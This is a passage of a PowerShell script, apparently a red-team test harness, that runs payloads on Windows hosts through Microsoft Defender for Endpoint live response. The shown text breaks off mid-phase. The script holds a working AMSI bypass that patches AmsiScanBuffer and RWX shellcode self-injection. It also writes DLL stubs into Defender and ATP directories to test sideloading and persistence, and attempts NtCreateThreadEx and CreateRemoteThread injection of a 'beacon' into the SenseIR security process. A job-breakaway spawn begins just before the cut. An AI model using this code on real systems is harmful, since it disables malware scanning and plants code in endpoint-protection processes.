Write-Output "=== PHASE 3D: RANDOM LIBRARY STRESS ==="

# Get library listing
Ensure-Token
$libFiles = @()
try {
    $lib = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $script:headers
    $libFiles = $lib.value | Where-Object { $_.fileName -match '\.ps1$' -and $_.fileName -ne 'st3_b64exec.ps1' -and $_.fileName -ne 'st3_argsforbidden.ps1' } | Select-Object -First 20
    Write-Output "Library: $($lib.value.Count) total files, $($libFiles.Count) .ps1 candidates"
} catch { Write-Output "LIBRARY_FETCH_FAIL: $($_.Exception.Message)" }

# Pick 4 random scripts and execute each with benign Args
$randomScripts = $libFiles | Get-Random -Count 4 -ErrorAction SilentlyContinue
$rIdx = 0
foreach ($rs in $randomScripts) {
    $rIdx++
    Run-Test "P3D_${rIdx}_RANDOM_$($rs.fileName -replace '\.ps1$','')" $ws2 $rs.fileName "RANDOM_STRESS_TEST_$rIdx"
    Start-Sleep -Seconds 15
}

Write-Output "`nPHASE 3D COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 4: INTERACTIVE SHELL -EVERY METHOD (6 tests)
# 3-command round-trip: whoami → hostname → Get-Date
# ============================================================
Write-Output "=== PHASE 4: INTERACTIVE SHELL ==="

# 4A: Interactive shell via B64 -fastest round-trip measurement
$shell_b64 = Encode-B64 @'
$start = Get-Date
$out = "=== INTERACTIVE_SHELL_B64 ===`n"
# Cmd 1: whoami
$c1 = whoami; $t1 = ((Get-Date) - $start).TotalMilliseconds
$out += "CMD1_WHOAMI: $c1 (${t1}ms)`n"
# Cmd 2: hostname
$c2 = hostname; $t2 = ((Get-Date) - $start).TotalMilliseconds
$out += "CMD2_HOSTNAME: $c2 (${t2}ms)`n"
# Cmd 3: detailed system info
$c3 = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'; $t3 = ((Get-Date) - $start).TotalMilliseconds
$out += "CMD3_DATE: $c3 (${t3}ms)`n"
# Cmd 4: process list
$c4 = (Get-Process | Measure-Object).Count; $t4 = ((Get-Date) - $start).TotalMilliseconds
$out += "CMD4_PROCS: $c4 (${t4}ms)`n"
# Cmd 5: registry read
$c5 = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').ProductName; $t5 = ((Get-Date) - $start).TotalMilliseconds
$out += "CMD5_OS: $c5 (${t5}ms)`n"
$out += "TOTAL_LOCAL_EXEC=${t5}ms`n"
Write-Output $out
'@
Run-Test "P4_A_SHELL_B64" $ws2 "st3_b64exec.ps1" $shell_b64
Start-Sleep -Seconds 15

# 4B: Interactive shell via DIRECT Args exec (st3_argsforbidden.ps1)
Run-Test "P4_B_SHELL_ARGS_DIRECT" $ws2 "st3_argsforbidden.ps1" '$s=Get-Date; $c1=whoami; $c2=hostname; $c3=Get-Date -Format "HH:mm:ss.fff"; $c4=(Get-Process).Count; $t=((Get-Date)-$s).TotalMilliseconds; Write-Output "ARGS_SHELL: USER=$c1 HOST=$c2 TIME=$c3 PROCS=$c4 EXEC=${t}ms"'
Start-Sleep -Seconds 15

# 4C: Multi-round API interactive loop -3 separate API calls, each reads previous
# Round 1: Execute command, store result in registry
$round1 = Encode-B64 @'
$cmd1 = whoami
Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r1" -Value "R1=$cmd1" -Force
Write-Output "ROUND1: $cmd1 STORED=OK"
'@
Run-Test "P4_C1_ROUND1" $ws2 "st3_b64exec.ps1" $round1
Start-Sleep -Seconds 15

# Round 2: Read previous result, execute new command, store
$round2 = Encode-B64 @'
$prev = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r1" -ErrorAction SilentlyContinue).i15_r1
$cmd2 = hostname
Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r2" -Value "R2=$cmd2 PREV=$prev" -Force
Write-Output "ROUND2: HOST=$cmd2 PREV_DATA=$prev CHAIN=OK"
'@
Run-Test "P4_C2_ROUND2" $ws2 "st3_b64exec.ps1" $round2
Start-Sleep -Seconds 15

# Round 3: Read all previous, execute final, cleanup
$round3 = Encode-B64 @'
$r1 = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r1" -ErrorAction SilentlyContinue).i15_r1
$r2 = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r2" -ErrorAction SilentlyContinue).i15_r2
$cmd3 = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r1" -ErrorAction SilentlyContinue
Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_r2" -ErrorAction SilentlyContinue
Write-Output "ROUND3: DATE=$cmd3 R1=$r1 R2=$r2 FULL_LOOP=OK"
'@
Run-Test "P4_C3_ROUND3" $ws2 "st3_b64exec.ps1" $round3
Start-Sleep -Seconds 15

# 4D: Interactive shell via Args on ws4 (Win11)
Run-Test "P4_D_SHELL_ARGS_WS4" $ws4 "st3_argsforbidden.ps1" '$s=Get-Date; $c1=whoami; $c2=hostname; $c3=Get-Date -Format "HH:mm:ss.fff"; $t=((Get-Date)-$s).TotalMilliseconds; Write-Output "WS4_SHELL: USER=$c1 HOST=$c2 TIME=$c3 EXEC=${t}ms"'
Start-Sleep -Seconds 15

Write-Output "`nPHASE 4 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 5: INJECTION CHAIN (7 tests)
# Self-inject → DLL sideload → NtCreateThreadEx SenseIR → Parent inject → Breakaway
# ============================================================
Write-Output "=== PHASE 5: INJECTION CHAIN ==="

# AMSI bypass needed for Add-Type P/Invoke
$amsiBypass = @'
try {
    $w = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);' -Name "K15I" -Namespace "W15I" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "AMSI=PATCHED`n"
} catch { $out += "AMSI_FAIL: $_`n" }
'@

# 5A: Self-injection (VirtualAlloc RWX + CreateThread in own process)
$selfInject = Encode-B64 @"
`$out = "=== SELF_INJECTION ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll")] public static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr fn, IntPtr p, uint f, ref uint tid);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
[DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);
[DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, uint s, uint t);
'@ -Name "S15A" -Namespace "W15A" -PassThru
    # Shellcode: mov eax, 0xDEADBEEF; ret
    `$sc = [byte[]](0xB8,0xEF,0xBE,0xAD,0xDE,0xC3)
    `$addr = `$rw::VirtualAlloc([IntPtr]::Zero, 4096, 0x3000, 0x40)
    `$out += "ALLOC=0x`$(`$addr.ToString('X'))`n"
    [System.Runtime.InteropServices.Marshal]::Copy(`$sc, 0, `$addr, `$sc.Length)
    `$tid = [uint32]0
    `$hThread = `$rw::CreateThread([IntPtr]::Zero, 0, `$addr, [IntPtr]::Zero, 0, [ref]`$tid)
    `$out += "THREAD=0x`$(`$hThread.ToString('X')) TID=`$tid`n"
    `$rw::WaitForSingleObject(`$hThread, 5000) | Out-Null
    `$exitCode = [uint32]0; `$rw::GetExitCodeThread(`$hThread, [ref]`$exitCode) | Out-Null
    `$out += "EXIT_CODE=0x`$(`$exitCode.ToString('X'))`n"
    if (`$exitCode -eq 0xDEADBEEF) { `$out += "SELF_INJECT=SUCCESS`n" } else { `$out += "SELF_INJECT=UNEXPECTED_EXIT`n" }
    `$rw::VirtualFree(`$addr, 0, 0x8000) | Out-Null
} catch { `$out += "SELF_INJECT_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P5_A_SELF_INJECT" $ws2 "st3_b64exec.ps1" $selfInject 240
Start-Sleep -Seconds 15

# 5B: DLL Sideloading Probe -write test DLL to Defender platform dirs
$dllSideload = Encode-B64 @"
`$out = "=== DLL_SIDELOAD_PROBE ===``n"
$amsiBypass
try {
    # Find Defender platform directories
    `$platformBase = "`$env:ProgramData\Microsoft\Windows Defender\Platform"
    `$platformDirs = Get-ChildItem `$platformBase -Directory -ErrorAction SilentlyContinue
    `$out += "PLATFORM_DIRS: `$(`$platformDirs.Count)`n"
    foreach (`$d in `$platformDirs) {
        `$out += "  DIR: `$(`$d.Name)`n"
        # Check MpCmdRun.exe exists and what DLLs it imports
        `$mpCmd = Join-Path `$d.FullName "MpCmdRun.exe"
        if (Test-Path `$mpCmd) {
            `$out += "    MpCmdRun.exe: EXISTS size=`$((Get-Item `$mpCmd).Length)`n"
            # Read PE imports -find DLLs MpCmdRun.exe loads
            `$bytes = [IO.File]::ReadAllBytes(`$mpCmd)
            `$peOff = [BitConverter]::ToInt32(`$bytes, 0x3C)
            `$numSections = [BitConverter]::ToUInt16(`$bytes, `$peOff + 6)
            `$optHdrSize = [BitConverter]::ToUInt16(`$bytes, `$peOff + 20)
            `$importRVA = [BitConverter]::ToUInt32(`$bytes, `$peOff + 24 + 120)  # Import table RVA
            `$out += "    PE_OFFSET=0x`$(`$peOff.ToString('X')) IMPORT_RVA=0x`$(`$importRVA.ToString('X'))`n"
        }
        # Test writability -try to plant a test file
        `$testPath = Join-Path `$d.FullName "__i15_sideload_test.dll"
        try {
            # Create minimal valid PE (MZ header + DOS stub + PE sig)
            `$minPE = [byte[]](0x4D,0x5A,0x90,0x00) + (New-Object byte[] 56) + [byte[]](0x50,0x45,0x00,0x00)
            [IO.File]::WriteAllBytes(`$testPath, `$minPE)
            `$out += "    WRITE_SUCCESS: `$testPath SIZE=`$(`$minPE.Length)`n"
            `$out += "    *** DEFENDER PLATFORM DIR IS WRITABLE -DLL SIDELOADING POSSIBLE! ***`n"
            # Verify it persists
            if (Test-Path `$testPath) {
                `$readBack = [IO.File]::ReadAllBytes(`$testPath)
                `$out += "    VERIFY: magic=`$([System.Text.Encoding]::ASCII.GetString(`$readBack,0,2)) size=`$(`$readBack.Length)`n"
            }
            # Store for cross-session verify
            Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_path" -Value `$testPath -Force
            Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_dir" -Value `$d.FullName -Force
            # DON'T delete -leave for cross-session test!
        } catch {
            `$out += "    WRITE_DENIED: `$_ (expected -Defender dirs usually TrustedInstaller-owned)`n"
        }
        # Try adjacent directories (writable temp, cache)
        foreach (`$sub in @('Temp','Cache','LocalCache')) {
            `$subPath = Join-Path `$d.FullName `$sub
            if (Test-Path `$subPath) {
                `$subTest = Join-Path `$subPath "__i15_test.dll"
                try { [IO.File]::WriteAllBytes(`$subTest, `$minPE); `$out += "    SUBDIR_WRITABLE: `$sub`n"; Remove-Item `$subTest -Force } catch {}
            }
        }
    }
    # Check Defender Advanced Threat Protection dirs
    `$atpDirs = @(
        "`$env:ProgramFiles\Windows Defender Advanced Threat Protection",
        "`$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection",
        "`$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads",
        "`$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache"
    )
    foreach (`$ad in `$atpDirs) {
        if (Test-Path `$ad) {
            `$testFile = Join-Path `$ad "__i15_sideload.dll"
            try {
                [IO.File]::WriteAllBytes(`$testFile, `$minPE)
                `$out += "ATP_DIR_WRITABLE: `$ad`n"
                `$out += "  *** ATP DIRECTORY WRITABLE -PERSISTENCE VIA DLL DROP! ***`n"
                # Leave for verify
            } catch { `$out += "ATP_DIR_DENIED: `$ad`n" }
        } else { `$out += "ATP_DIR_MISSING: `$ad`n" }
    }
    # SenseIR loaded modules -what DLLs does SenseIR load?
    `$sir = Get-Process -Name "SenseIR" -ErrorAction SilentlyContinue | Select -First 1
    if (`$sir) {
        `$out += "SENSEIR_MODULES (`$(`$sir.Modules.Count) total):`n"
        foreach (`$m in (`$sir.Modules | Select -First 25)) {
            `$writable = `$false
            try { [IO.File]::OpenWrite(`$m.FileName).Close(); `$writable = `$true } catch {}
            `$out += "  `$(`$m.ModuleName) path=`$(`$m.FileName) writable=`$writable`n"
        }
    }
} catch { `$out += "DLL_SIDELOAD_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P5_B_DLL_SIDELOAD" $ws2 "st3_b64exec.ps1" $dllSideload 240
Start-Sleep -Seconds 15

# 5C: Cross-session verify -new LR session reads from parent injection memory
$crossVerify = Encode-B64 @"
`$out = "=== CROSS_SESSION_VERIFY ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, uint s, ref uint r);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
'@ -Name "S15C" -Namespace "W15C" -PassThru
    # Check parent injection (from Phase 5E)
    `$parentAddr = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_parent_addr" -ErrorAction SilentlyContinue).i15_parent_addr
    `$parentPid = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_parent_pid" -ErrorAction SilentlyContinue).i15_parent_pid
    `$out += "PARENT_STORED: addr=`$parentAddr pid=`$parentPid`n"
    if (`$parentAddr -and `$parentPid) {
        `$proc = Get-Process -Id `$parentPid -ErrorAction SilentlyContinue
        `$out += "PARENT_ALIVE=`$(`$proc -ne `$null) NAME=`$(`$proc.Name)`n"
        if (`$proc) {
            `$hProc = `$rw::OpenProcess(0x0010, `$false, `$parentPid)
            `$out += "PARENT_OPEN_READ=0x`$(`$hProc.ToString('X'))`n"
            if (`$hProc -ne [IntPtr]::Zero) {
                `$marker = New-Object byte[] 16
                `$readBytes = [uint32]0
                `$rw::ReadProcessMemory(`$hProc, [IntPtr](`$parentAddr + 208), `$marker, 16, [ref]`$readBytes) | Out-Null
                `$markerStr = [System.Text.Encoding]::ASCII.GetString(`$marker, 0, 4)
                `$out += "PARENT_MARKER: `$(`$marker[0..3] | % {`$_.ToString('X2')}) ASCII=`$markerStr readBytes=`$readBytes`n"
                if (`$markerStr -eq 'I15P') {
                    `$out += "*** PARENT INJECTION PERSISTS ACROSS LR SESSIONS -MEMORY-ONLY BEACON IN SENSEIR! ***`n"
                } elseif (`$readBytes -gt 0) {
                    `$out += "PARENT_MARKER_MISMATCH (memory reallocated or overwritten)`n"
                } else {
                    `$out += "PARENT_READ_FAILED (PPL blocks VM_READ)`n"
                }
                `$rw::CloseHandle(`$hProc) | Out-Null
            }
        } else { `$out += "PARENT_PROCESS_GONE (SenseIR restarted -memory lost)`n" }
    }
    # Also check DLL sideload test persistence
    `$dllPath = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_path" -ErrorAction SilentlyContinue).i15_dll_path
    if (`$dllPath) {
        `$out += "DLL_SIDELOAD_PERSISTS=`$(Test-Path `$dllPath)`n"
    }
    # Cleanup registry
    Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_parent_addr" -ErrorAction SilentlyContinue
    Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_parent_pid" -ErrorAction SilentlyContinue
    `$out += "CLEANUP=OK`n"
} catch { `$out += "VERIFY_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P5_C_CROSS_SESSION" $ws2 "st3_b64exec.ps1" $crossVerify 240
Start-Sleep -Seconds 15

# 5D: NtCreateThreadEx against SenseIR (PPL=0x51 -LaraC2 approach)
$senseIRInject = Encode-B64 @"
`$out = "=== SENSEIR_NTCREATETHREADEX ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("ntdll.dll")] public static extern int NtOpenProcess(ref IntPtr h, uint access, ref OBJECT_ATTRIBUTES oa, ref CLIENT_ID ci);
[DllImport("ntdll.dll")] public static extern int NtAllocateVirtualMemory(IntPtr h, ref IntPtr ba, IntPtr zb, ref IntPtr rs, uint at, uint pr);
[DllImport("ntdll.dll")] public static extern int NtWriteVirtualMemory(IntPtr h, IntPtr ba, byte[] buf, uint len, ref uint written);
[DllImport("ntdll.dll")] public static extern int NtCreateThreadEx(ref IntPtr ht, uint access, IntPtr oa, IntPtr hp, IntPtr fn, IntPtr arg, bool suspended, uint stksz, uint stkcommit, uint stkreserve, IntPtr attrList);
[DllImport("ntdll.dll")] public static extern int NtProtectVirtualMemory(IntPtr h, ref IntPtr ba, ref IntPtr rs, uint np, ref uint op);
[DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int c, byte[] bi, uint bl, ref uint rl);
[DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[StructLayout(LayoutKind.Sequential)] public struct OBJECT_ATTRIBUTES { public int Length; public IntPtr RootDirectory; public IntPtr ObjectName; public uint Attributes; public IntPtr SecurityDescriptor; public IntPtr SecurityQualityOfService; }
[StructLayout(LayoutKind.Sequential)] public struct CLIENT_ID { public IntPtr UniqueProcess; public IntPtr UniqueThread; }
'@ -Name "S15D" -Namespace "W15D" -PassThru
    # Find SenseIR PID (our parent)
    `$myProc = Get-Process -Id `$PID
    `$parent = Get-Process -Id (Get-CimInstance Win32_Process -Filter "ProcessId=`$PID" | Select -ExpandProperty ParentProcessId) -ErrorAction SilentlyContinue
    `$out += "MY_PID=`$PID PARENT=`$(`$parent.Id):(`$(`$parent.Name))`n"
    # Find SenseIR
    `$senseIR = Get-Process -Name "SenseIR" -ErrorAction SilentlyContinue | Select -First 1
    `$out += "SENSEIR_PID=`$(`$senseIR.Id)`n"
    if (`$senseIR) {
        # Try OpenProcess with different access levels
        `$accessTests = @(
            @{Name='ALL_ACCESS';  Val=0x001FFFFF},
            @{Name='VM_WRITE';    Val=0x0020},
            @{Name='VM_READ';     Val=0x0010},
            @{Name='VM_OPER';     Val=0x0008},
            @{Name='CREATE_THRD'; Val=0x0002},
            @{Name='DUP_HANDLE';  Val=0x0040},
            @{Name='SUSPEND';     Val=0x0800},
            @{Name='TERMINATE';   Val=0x0001},
            @{Name='QUERY_LTD';   Val=0x1000}
        )
        foreach (`$at in `$accessTests) {
            `$h = `$rw::OpenProcess(`$at.Val, `$false, `$senseIR.Id)
            `$ok = `$h -ne [IntPtr]::Zero
            `$out += "  `$(`$at.Name)(0x`$(`$at.Val.ToString('X'))): `$(if(`$ok){'GRANTED'}else{'DENIED'})`n"
            if (`$ok) { `$rw::CloseHandle(`$h) | Out-Null }
        }
        # Try NtOpenProcess with ALL_ACCESS
        `$hTarget = [IntPtr]::Zero
        `$oa = New-Object W15D.S15D+OBJECT_ATTRIBUTES
        `$oa.Length = [System.Runtime.InteropServices.Marshal]::SizeOf(`$oa)
        `$ci = New-Object W15D.S15D+CLIENT_ID
        `$ci.UniqueProcess = [IntPtr]`$senseIR.Id
        `$ntStatus = `$rw::NtOpenProcess([ref]`$hTarget, 0x001FFFFF, [ref]`$oa, [ref]`$ci)
        `$out += "NtOpenProcess(ALL_ACCESS): NTSTATUS=0x`$(`$ntStatus.ToString('X'))`n"
        if (`$ntStatus -eq 0 -and `$hTarget -ne [IntPtr]::Zero) {
            # Try allocation
            `$baseAddr = [IntPtr]::Zero
            `$regionSize = [IntPtr]4096
            `$allocStatus = `$rw::NtAllocateVirtualMemory(`$hTarget, [ref]`$baseAddr, [IntPtr]::Zero, [ref]`$regionSize, 0x3000, 0x40)
            `$out += "NtAllocateVirtualMemory: NTSTATUS=0x`$(`$allocStatus.ToString('X')) ADDR=0x`$(`$baseAddr.ToString('X'))`n"
            if (`$allocStatus -eq 0) {
                # Try write
                `$sc = [byte[]](0xB8,0xEF,0xBE,0xAD,0xDE,0xC3) # mov eax, DEADBEEF; ret
                `$written = [uint32]0
                `$writeStatus = `$rw::NtWriteVirtualMemory(`$hTarget, `$baseAddr, `$sc, [uint32]`$sc.Length, [ref]`$written)
                `$out += "NtWriteVirtualMemory: NTSTATUS=0x`$(`$writeStatus.ToString('X')) bytes=`$written`n"
                if (`$writeStatus -eq 0) {
                    # Try CRT
                    `$hThread = [IntPtr]::Zero
                    `$crtStatus = `$rw::NtCreateThreadEx([ref]`$hThread, 0x1FFFFF, [IntPtr]::Zero, `$hTarget, `$baseAddr, [IntPtr]::Zero, `$false, 0, 0, 0, [IntPtr]::Zero)
                    `$out += "NtCreateThreadEx: NTSTATUS=0x`$(`$crtStatus.ToString('X')) THREAD=0x`$(`$hThread.ToString('X'))`n"
                    if (`$crtStatus -eq 0) {
                        `$out += "*** SENSEIR INJECTION SUCCESS -CODE EXECUTING IN PPL PROCESS! ***`n"
                    }
                }
            }
            `$rw::CloseHandle(`$hTarget) | Out-Null
        } else {
            `$out += "NtOpenProcess DENIED -PPL blocks PROCESS_ALL_ACCESS as expected`n"
            # Try with QUERY_LIMITED only
            `$hLtd = [IntPtr]::Zero
            `$ntS2 = `$rw::NtOpenProcess([ref]`$hLtd, 0x1000, [ref]`$oa, [ref]`$ci)
            `$out += "NtOpenProcess(QUERY_LTD): NTSTATUS=0x`$(`$ntS2.ToString('X'))`n"
            if (`$ntS2 -eq 0) {
                # Query protection level
                `$pplBuf = New-Object byte[] 4
                `$retLen = [uint32]0
                `$rw::NtQueryInformationProcess(`$hLtd, 61, `$pplBuf, 4, [ref]`$retLen) | Out-Null
                `$out += "PPL_RAW=0x`$(`$pplBuf[0].ToString('X2')) TYPE=`$(`$pplBuf[0] -band 7) SIGNER=`$((`$pplBuf[0] -shr 4) -band 0xF)`n"
                `$rw::CloseHandle(`$hLtd) | Out-Null
            }
        }
    }
} catch { `$out += "SENSEIR_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P5_D_SENSEIR_INJECT" $ws2 "st3_b64exec.ps1" $senseIRInject 300
Start-Sleep -Seconds 15

# 5E: Self-parent injection -inject beacon into OUR parent SenseIR for cross-session memory ops
$parentInject = Encode-B64 @"
`$out = "=== SELF_PARENT_INJECTION ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint pr);
[DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, uint s, ref uint w);
[DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, uint s, ref uint r);
[DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr fn, IntPtr p, uint f, ref uint tid);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
[DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int c, byte[] bi, uint bl, ref uint rl);
'@ -Name "S15E" -Namespace "W15E" -PassThru
    # Find our parent process (should be SenseIR.exe)
    `$parentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=`$PID" | Select -ExpandProperty ParentProcessId)
    `$parent = Get-Process -Id `$parentPid -ErrorAction SilentlyContinue
    `$out += "MY_PID=`$PID PARENT_PID=`$parentPid PARENT_NAME=`$(`$parent.Name)`n"
    # Query PPL level of parent
    `$hQuery = `$rw::OpenProcess(0x1000, `$false, `$parentPid) # QUERY_LIMITED
    if (`$hQuery -ne [IntPtr]::Zero) {
        `$pplBuf = New-Object byte[] 4
        `$retLen = [uint32]0
        `$rw::NtQueryInformationProcess(`$hQuery, 61, `$pplBuf, 4, [ref]`$retLen) | Out-Null
        `$pplVal = `$pplBuf[0]
        `$pplType = `$pplVal -band 7
        `$pplSigner = (`$pplVal -shr 4) -band 0xF
        `$out += "PARENT_PPL: raw=0x`$(`$pplVal.ToString('X2')) type=`$pplType signer=`$pplSigner`n"
        `$rw::CloseHandle(`$hQuery) | Out-Null
    }
    # Try full access chain against parent (SenseIR)
    `$accessTests = @(0x001FFFFF, 0x0020, 0x0010, 0x0008, 0x0002, 0x0800, 0x0001, 0x1000, 0x0040)
    `$accessNames = @('ALL_ACCESS','VM_WRITE','VM_READ','VM_OPER','CREATE_THRD','SUSPEND','TERMINATE','QUERY_LTD','DUP_HANDLE')
    for (`$i=0; `$i -lt `$accessTests.Count; `$i++) {
        `$h = `$rw::OpenProcess(`$accessTests[`$i], `$false, `$parentPid)
        `$ok = `$h -ne [IntPtr]::Zero
        `$out += "  PARENT `$(`$accessNames[`$i])(0x`$(`$accessTests[`$i].ToString('X'))): `$(if(`$ok){'GRANTED'}else{'DENIED err='+[System.Runtime.InteropServices.Marshal]::GetLastWin32Error()})`n"
        if (`$ok) { `$rw::CloseHandle(`$h) | Out-Null }
    }
    # If parent is PPL=0x00 (non-protected), attempt full inject chain
    `$hProc = `$rw::OpenProcess(0x001FFFFF, `$false, `$parentPid)
    if (`$hProc -ne [IntPtr]::Zero) {
        `$out += "PARENT_OPEN=SUCCESS -attempting inject into `$(`$parent.Name)`n"
        # Beacon marker: 256 bytes, NOP sled + mov eax,0xBEACBEAC; ret + ASCII marker "I15P" at offset 208
        `$sc = New-Object byte[] 256
        for (`$j=0; `$j -lt 200; `$j++) { `$sc[`$j] = 0x90 }
        `$sc[200] = 0xB8; `$sc[201] = 0xAC; `$sc[202] = 0xBE; `$sc[203] = 0xAC; `$sc[204] = 0xBE; `$sc[205] = 0xC3
        `$sc[208] = 0x49; `$sc[209] = 0x31; `$sc[210] = 0x35; `$sc[211] = 0x50 # I15P
        `$alloc = `$rw::VirtualAllocEx(`$hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
        `$out += "ALLOC=0x`$(`$alloc.ToString('X'))`n"
        `$written = [uint32]0
        `$rw::WriteProcessMemory(`$hProc, `$alloc, `$sc, [uint32]`$sc.Length, [ref]`$written) | Out-Null
        `$out += "WRITTEN=`$written bytes`n"
        # Verify write
        `$verify = New-Object byte[] 16
        `$readBytes = [uint32]0
        `$rw::ReadProcessMemory(`$hProc, [IntPtr](`$alloc.ToInt64()+200), `$verify, 16, [ref]`$readBytes) | Out-Null
        `$out += "VERIFY: `$(`$verify[0..5] | % {`$_.ToString('X2')}) readBytes=`$readBytes`n"
        # CRT at offset 200
        `$tid = [uint32]0
        `$hThread = `$rw::CreateRemoteThread(`$hProc, [IntPtr]::Zero, 0, [IntPtr](`$alloc.ToInt64()+200), [IntPtr]::Zero, 0, [ref]`$tid)
        `$out += "CRT=0x`$(`$hThread.ToString('X')) TID=`$tid`n"
        `$rw::WaitForSingleObject(`$hThread, 5000) | Out-Null
        `$exitCode = [uint32]0; `$rw::GetExitCodeThread(`$hThread, [ref]`$exitCode) | Out-Null
        `$out += "EXIT_CODE=0x`$(`$exitCode.ToString('X'))`n"
        if (`$exitCode -eq 0xBEACBEAC) {
            `$out += "*** SELF-PARENT INJECTION SUCCESS -CODE RAN IN `$(`$parent.Name) (PID `$parentPid)! ***`n"
        }
        # Store addr+pid for cross-session reuse
        Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_parent_addr" -Value `$alloc.ToInt64() -Force
        Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_parent_pid" -Value `$parentPid -Force
        `$out += "STORED: addr=`$(`$alloc.ToInt64()) pid=`$parentPid`n"
        `$out += "MEMORY_LEFT_IN_PARENT=TRUE (cross-session reuse)`n"
        `$rw::CloseHandle(`$hProc) | Out-Null
    } else {
        `$err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        `$out += "PARENT_OPEN=DENIED err=`$err -PPL blocks full access as expected`n"
        `$out += "NOTE: On PPL=0x51 (SenseIR), VM_WRITE/CREATE_THREAD denied, only SUSPEND/TERMINATE/QUERY granted`n"
    }
} catch { `$out += "PARENT_INJECT_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P5_E_PARENT_INJECT" $ws2 "st3_b64exec.ps1" $parentInject 300
Start-Sleep -Seconds 15

# 5F: Breakaway process spawn (CREATE_BREAKAWAY_FROM_JOB + DETACHED)
$breakaway = Encode-B64 @"
`$out = "=== BREAKAWAY_PROCESS ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll", CharSet=CharSet.Unicode)] public static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta, bool inh, uint flags, IntPtr env, string dir, ref STARTUPINFO si, ref PROCESS_INFORMATION pi);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
